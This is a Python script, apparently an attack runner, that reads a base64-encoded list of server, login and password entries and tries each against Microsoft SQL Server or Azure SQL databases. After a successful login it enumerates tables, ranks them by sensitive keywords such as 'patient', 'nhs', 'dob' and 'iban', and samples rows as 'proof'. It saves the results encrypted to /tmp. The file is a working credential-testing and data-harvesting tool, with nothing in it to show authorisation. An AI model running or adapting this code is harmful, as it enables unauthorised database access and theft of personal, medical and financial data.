import os,json,base64,sys,time
from collections import Counter
try:
    from cryptography.hazmat.primitives.ciphers.aead import AESGCM
    HAS_CRYPTO=True
except Exception:
    HAS_CRYPTO=False
try:
    import pytds
    HAS_PYTDS=True
except Exception:
    HAS_PYTDS=False

# pytds reopen runner: different TDS prelogin implementation than pyodbc Driver 18,
# 60s login timeout, retry-once on HYT00, GLOBAL connection cap, ALWAYS emits an
# encrypted artifact (fixed-reval.py robustness: BOM-strip + JSONL/array tolerance).
KW=["user","account","customer","patient","member","policy","recipient","address",
    "contact","login","credential","token","invoice","claim","pack","job",
    "document","letter","scheme","nhs","dob","surname","forename","premium",
    "commission","sort","iban","value","fund"]
MAXCONN=12
_nonce=b"\x11"*12
_state={"tested":0,"ok":0,"conn_used":0,"results":[]}

def enc_write(obj):
    out=json.dumps(obj).encode("utf-8")
    keyb=None
    try:
        kb=base64.b64decode(os.environ.get("REVAL_NT_KEY","").replace("\ufeff","").strip())
        if len(kb) in (16,24,32): keyb=kb
    except Exception:
        keyb=None
    if (not HAS_CRYPTO) or keyb is None:
        # never lose the run: unencrypted fallback (results hold NO passwords)
        with open("/tmp/out.enc","wb") as f:
            f.write(b"PLAIN:"+out)
        return
    ct=AESGCM(keyb).encrypt(_nonce,out,None)
    with open("/tmp/out.enc","wb") as f:
        f.write(_nonce+ct)

def mask(v):
    s=str(v)
    return (s[:2]+"***") if len(s)>2 else "***"

def load_matrix():
    s=os.environ.get("REVAL_NT_MATRIX_B64","").replace("\ufeff","").strip()
    if not s: return None,"EMPTY_PAYLOAD_SECRET"
    try:
        txt=base64.b64decode(s).decode("utf-8")
    except Exception as e:
        return None,"B64_DECODE:"+str(e)[:120]
    pairs=[]; t=txt.lstrip()
    if t.startswith("["):
        pairs=json.loads(txt)
    else:
        for line in txt.splitlines():
            line=line.strip()
            if line: pairs.append(json.loads(line))
    return pairs,None

# cascade of kwarg sets: newest pytds TLS params first, degrade gracefully so a
# missing-kwarg TypeError never masks a real auth verdict on older pytds builds.
KWSETS=[
  dict(login_timeout=60,timeout=90,encrypt=True,trust_server_certificate=True),
  dict(login_timeout=60,timeout=90,encrypt=True),
  dict(login_timeout=60,timeout=90),
  dict(login_timeout=60),
  {},
]

def classify(exc):
    m=str(exc); ml=m.lower(); cn=type(exc).__name__.lower()
    if "40615" in m: return "40615"
    if "18456" in m: return "18456"
    if "4060" in m or "cannot open database" in ml: return "4060"
    if ("login timeout" in ml or "timed out" in ml or "timeout expired" in ml
            or "logintimeout" in cn or "connectiontimeout" in cn
            or "connectiontimeouterror" in cn):
        return "HYT00"
    if any(k in ml for k in ("ssl","tls","certificate","encryption","encrypt",
                             "self signed","verify","handshake","priv",
                             "bad record mac","decrypt")):
        return "TLS_RESP"
    return "OTHER"

def attempt(p):
    server=p["server"]; db=p.get("database") or "master"
    login=p.get("login") or p.get("user")
    if login and "@" not in login:
        login=login+"@"+server
    pwd=p["password"]
    row={"server":server,"db":db,"login":login,"status":None}
    if _state["conn_used"]>=MAXCONN:
        row["status"]="CAP_STOP"; return row,False
    _state["conn_used"]+=1
    conn=None; last=None
    for extra in KWSETS:
        try:
            conn=pytds.connect(dsn=server,port=1433,database=db,user=login,
                               password=pwd,**extra)
            break
        except TypeError as te:
            last=te; continue
        except Exception as e:
            last=e; break
    try:
        if conn is None:
            row["status"]=classify(last)
            row["detail"]=str(last)[:200]
            return row,row["status"]=="HYT00"
        cur=conn.cursor()
        cur.execute("SELECT SUSER_SNAME()")
        row["sess"]=cur.fetchone()[0]; row["status"]="OK"; _state["ok"]+=1
        try:
            cur.execute("SELECT COUNT(*) FROM sys.tables"); row["tables"]=cur.fetchone()[0]
        except Exception as e:
            row["tables_err"]=str(e)[:80]
        tn=None
        try:
            cur.execute("SELECT name FROM sys.tables WHERE type='U'")
            names=[r[0] for r in cur.fetchall()]
            scored=sorted(names,key=lambda n:(0 if any(k in n.lower() for k in KW) else 1,n))
            if scored: tn=scored[0]
        except Exception: pass
        if tn:
            try:
                cur.execute("SELECT TOP 5 * FROM [%s]"%tn.replace("]","]]"))
                cols=[d[0] for d in cur.description]; rows=cur.fetchall()
                row["proof"]={"table":tn,"columns":cols,"rows":len(rows),
                              "sample":[[mask(c) for c in r] for r in rows]}
            except Exception as e:
                row["proof_err"]=str(e)[:120]
        return row,False
    except Exception as e:
        row["status"]=classify(e); row["detail"]=str(e)[:200]
        return row,row["status"]=="HYT00"
    finally:
        if conn:
            try: conn.close()
            except Exception: pass

def main():
    try:
        print("ENVLEN mat=%d key=%d"%(
            len(os.environ.get("REVAL_NT_MATRIX_B64","")),
            len(os.environ.get("REVAL_NT_KEY",""))))
    except Exception:
        pass
    if not HAS_PYTDS:
        enc_write({"tested":0,"ok":0,"results":[],"error":"NO_PY_TDS"})
        print("TESTED=0 OK=0"); print("ERR=NO_PY_TDS"); return
    pairs,err=load_matrix()
    if err:
        enc_write({"tested":0,"ok":0,"results":[],"error":err})
        print("TESTED=0 OK=0"); print("ERR="+err); return
    retry=[]
    for p in pairs:
        if _state["conn_used"]>=MAXCONN: break
        row,hung=attempt(p); _state["results"].append(row)
        if hung: retry.append(p)
        time.sleep(5)
    for p in retry:
        if _state["conn_used"]>=MAXCONN: break
        time.sleep(5)
        row,hung=attempt(p); row["retry"]=True; _state["results"].append(row)
    _state["tested"]=len(_state["results"])
    enc_write(_state)
    print("TESTED=%d OK=%d CONN=%d"%(_state["tested"],_state["ok"],_state["conn_used"]))
    print("TALLY=%s"%json.dumps(dict(Counter(r["status"] for r in _state["results"]))))

try:
    main()
except Exception as e:
    _state["error"]="FATAL:"+str(e)[:200]
    try: enc_write(_state)
    except Exception: pass
    print("TESTED=%d OK=0"%len(_state.get("results",[])))
    print("FATAL")
